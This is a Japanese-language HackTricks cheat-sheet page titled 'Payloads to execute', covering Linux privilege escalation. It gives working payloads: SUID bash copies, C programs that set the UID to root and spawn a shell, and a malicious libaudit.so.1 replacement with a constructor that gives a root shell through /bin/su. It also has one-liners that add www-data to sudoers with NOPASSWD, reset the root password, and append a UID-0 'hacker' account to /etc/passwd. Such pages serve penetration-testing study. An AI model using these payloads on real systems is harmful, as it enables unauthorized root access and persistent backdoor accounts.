# <span class="translation-source-anchor" id="payloads-to-execute"></span>実行するペイロード

{{#include ../../banners/hacktricks-training.md}}

## Bash

`bash -p`は特権モードを有効にします。Bashの起動時に実ユーザーIDと実効ユーザーIDが異なる場合、実効ユーザーIDを実ユーザーIDにリセットしません。結果として起動するシェルの権限は、呼び出し元が持つ既存の認証情報に左右されます。<sup>[[1]](#references)[[3]](#references)</sup>

```bash
cp /bin/bash /tmp/b && chmod +s /tmp/b
/bin/b -p #Maintains root privileges from suid, working in debian & buntu
```

## C

`setresuid`は、許可されている場合、実ユーザーID、実効ユーザーID、保存ユーザーIDを変更します。一方、`setuid`は実効ユーザーIDを変更し、特権を持つ呼び出し元の場合は実ユーザーIDと保存ユーザーIDも設定することがあります。`execve`は、現在のプロセスイメージを指定されたプログラムに置き換えます。<sup>[[2]](#references)[[3]](#references)[[4]](#references)</sup>これらの例では戻り値のチェックを省略しています。どちらの認証情報変更呼び出しも、UID 0であっても失敗することがあります。<sup>[[2]](#references)[[3]](#references)</sup>

```c
//gcc payload.c -o payload
int main(void){
    setresuid(0, 0, 0); //Set as user suid user
    system("/bin/sh");
    return 0;
}
```

```c
//gcc payload.c -o payload
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>

int main(){
    setuid(getuid());
    system("/bin/bash");
    return 0;
}
```

```c
// Privesc to user id: 1000
#define _GNU_SOURCE
#include <stdlib.h>
#include <unistd.h>

int main(void) {
    char *const paramList[10] = {"/bin/bash", "-p", NULL};
    const int id = 1000;
    setresuid(id, id, id);
    execve(paramList[0], paramList, NULL);
    return 0;
}
```

## <span class="translation-source-anchor" id="overwriting-a-file-to-escalate-privileges"></span>ファイルを上書きして権限を昇格する

### <span class="translation-source-anchor" id="common-files"></span>一般的なファイル

これらは一般的なローカル権限制御ファイルおよびインターフェースです。`/etc/passwd`には7フィールド形式のアカウントレコードが保存され、`/etc/shadow`には暗号化されたパスワードデータが保存される場合があり、`sudoers`はsudoの権限と`NOPASSWD`などのタグを定義します、また、Dockerのデフォルトのデーモンエンドポイントは、Unixソケット`/var/run/docker.sock`です。このソケットへのアクセスにより、ホストをrootレベルで制御できる場合があります。<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- パスワード付きユーザーを _/etc/passwd_ に追加する
- _/etc/shadow_ 内のパスワードを変更する
- _/etc/sudoers_ のsudoersにユーザーを追加する
- Dockerソケット（通常は _/run/docker.sock_ または _/var/run/docker.sock_）を通じてDockerを悪用する

### <span class="translation-source-anchor" id="overwriting-a-library"></span>ライブラリを上書きする

バイナリが使用する共有ライブラリを確認します。この例では、`/bin/su`を`ldd`で調べます。<sup>[[9]](#references)</sup>

```bash
ldd /bin/su
        linux-vdso.so.1 (0x00007ffef06e9000)
        libpam.so.0 => /lib/x86_64-linux-gnu/libpam.so.0 (0x00007fe473676000)
        libpam_misc.so.0 => /lib/x86_64-linux-gnu/libpam_misc.so.0 (0x00007fe473472000)
        libaudit.so.1 => /lib/x86_64-linux-gnu/libaudit.so.1 (0x00007fe473249000)
        libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fe472e58000)
        libdl.so.2 => /lib/x86_64-linux-gnu/libdl.so.2 (0x00007fe472c54000)
        libcap-ng.so.0 => /lib/x86_64-linux-gnu/libcap-ng.so.0 (0x00007fe472a4f000)
        /lib64/ld-linux-x86-64.so.2 (0x00007fe473a93000)
```

`ldd`は共有オブジェクトの依存関係を報告します。一方、動的リンカーはELFメタデータと検索規則を使って、実行時にそれらを読み込みます。<sup>[[9]](#references)[[10]](#references)</sup>

候補の1つを調べるには、`objdump -T`を使って`su`の動的シンボルテーブルを出力し、監査関連の名前で絞り込みます。<sup>[[11]](#references)</sup>

```bash
objdump -T /bin/su | grep audit
0000000000000000      DF *UND*  0000000000000000              audit_open
0000000000000000      DF *UND*  0000000000000000              audit_log_user_message
0000000000000000      DF *UND*  0000000000000000              audit_log_acct_message
000000000020e968 g    DO .bss   0000000000000004  Base        audit_fd
```

`audit_open`、`audit_log_user_message`、`audit_log_acct_message`はlibauditの関数です。この出力では、`audit_fd`は`su`の`.bss`で定義されたデータオブジェクトとして表示されています。<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>置き換えるライブラリは、ローダーが解決する未定義シンボルに対して互換性のある定義をエクスポートする必要があります。関数とデータのABIが一致しない場合、シンボルの再配置時や呼び出し時にプロセスが失敗することがあります。<sup>[[10]](#references)[[11]](#references)</sup>

GCCの`constructor`属性により、サポート対象の環境では`inject`が`main`より前に自動的に呼び出されます。<sup>[[15]](#references)</sup>

```c
#include<stdio.h>
#include<stdlib.h>
#include<unistd.h>

//gcc -shared -o /lib/x86_64-linux-gnu/libaudit.so.1 -fPIC inject.c

int audit_open;
int audit_log_acct_message;
int audit_log_user_message;
int audit_fd;

void inject()__attribute__((constructor));

void inject()
{
    setuid(0);
    setgid(0);
    system("/bin/bash");
}
```

特権を持つ **`/bin/su`** プロセスが置き換えたライブラリの読み込みに成功すると、このコンストラクターは、そのプロセスの権限で **`/bin/bash`** を起動できます。正確な結果は環境によって異なります。<sup>[[10]](#references)[[15]](#references)</sup>

## <span class="translation-source-anchor" id="scripts"></span>スクリプト

rootに何かを実行させられますか？

`sudoers`ではポリシーエントリに`NOPASSWD`タグを使用し、`chpasswd`は標準入力から`user:password`形式のペアを読み取り、`/etc/passwd`にはコロンで区切られた7つのアカウントフィールドがあります。以下の例は、関連ファイルが実行プロセスから書き込み可能であることを前提としています。<sup>[[5]](#references)[[6]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="www-data-to-sudoers"></span>**www-dataをsudoersに追加**

```bash
echo 'chmod 777 /etc/sudoers && echo "www-data ALL=NOPASSWD:ALL" >> /etc/sudoers && chmod 440 /etc/sudoers' > /tmp/update
```

### <span class="translation-source-anchor" id="change-root-password"></span>**rootのパスワードを変更**

```bash
echo "root:hacked" | chpasswd
```

### <span class="translation-source-anchor" id="add-new-root-user-to-etcpasswd"></span>/etc/passwdに新しいrootユーザーを追加

最終的なペイロードは、生成された`crypt`ハッシュを受け付ける対象によって異なります。Debianの`mkpasswd -m sha-512`はSHA-512 crypt（`$6$`）に対応し、OpenSSLの`passwd -1 -salt`はMD5ベースのBSDアルゴリズム（`$1$`）を使用します。<sup>[[17]](#references)[[18]](#references)</sup>

```bash
echo hacker:$((mkpasswd -m SHA-512 myhackerpass || openssl passwd -1 -salt mysalt myhackerpass || echo '$1$mysalt$7DTZJIc9s6z60L6aj0Sui.') 2>/dev/null):0:0::/:/bin/bash >> /etc/passwd
```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Set組み込みコマンド（Bashリファレンスマニュアル）](https://www.gnu.org/s/bash/manual/html_node/The-Set-Builtin.html)
- [2] [setresuid(2) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man2/setresuid.2.html)
- [3] [setuid(2) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man2/setuid.2.html)
- [4] [execve(2) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man2/execve.2.html)
- [5] [passwd(5) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man5/passwd.5.html)
- [6] [sudoers(5) — Debianマニュアルページ](https://manpages.debian.org/testing/sudo/sudoers.5.en.html)
- [7] [Dockerデーモンソケットの保護](https://docs.docker.com/engine/security/protect-access/)
- [8] [dockerd — Dockerドキュメント](https://docs.docker.com/reference/cli/dockerd/)
- [9] [ldd(1) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man1/ldd.1.html)
- [10] [ld.so(8) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [11] [objdump（GNU Binary Utilities）](https://sourceware.org/binutils/docs/binutils/objdump.html)
- [12] [audit_open(3) — Debianマニュアルページ](https://manpages.debian.org/trixie/libaudit-dev/audit_open.3.en.html)
- [13] [audit_log_user_message(3) — Debianマニュアルページ](https://manpages.debian.org/testing/libaudit-dev/audit_log_user_message.3.en.html)
- [14] [audit_log_acct_message(3) — Debianマニュアルページ](https://manpages.debian.org/testing/libaudit-dev/audit_log_acct_message.3.en.html)
- [15] [共通属性（GNUコンパイラコレクションの使用）](https://gcc.gnu.org/onlinedocs/gcc/Common-Attributes.html)
- [16] [chpasswd(8) — Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/chpasswd.8.html)
- [17] [mkpasswd.c — Debian Sources](https://sources.debian.org/src/whois/5.5.17/mkpasswd.c)
- [18] [openssl-passwd — OpenSSL ドキュメント](https://docs.openssl.org/master/man1/openssl-passwd/)

{{#include ../../banners/hacktricks-training.md}}
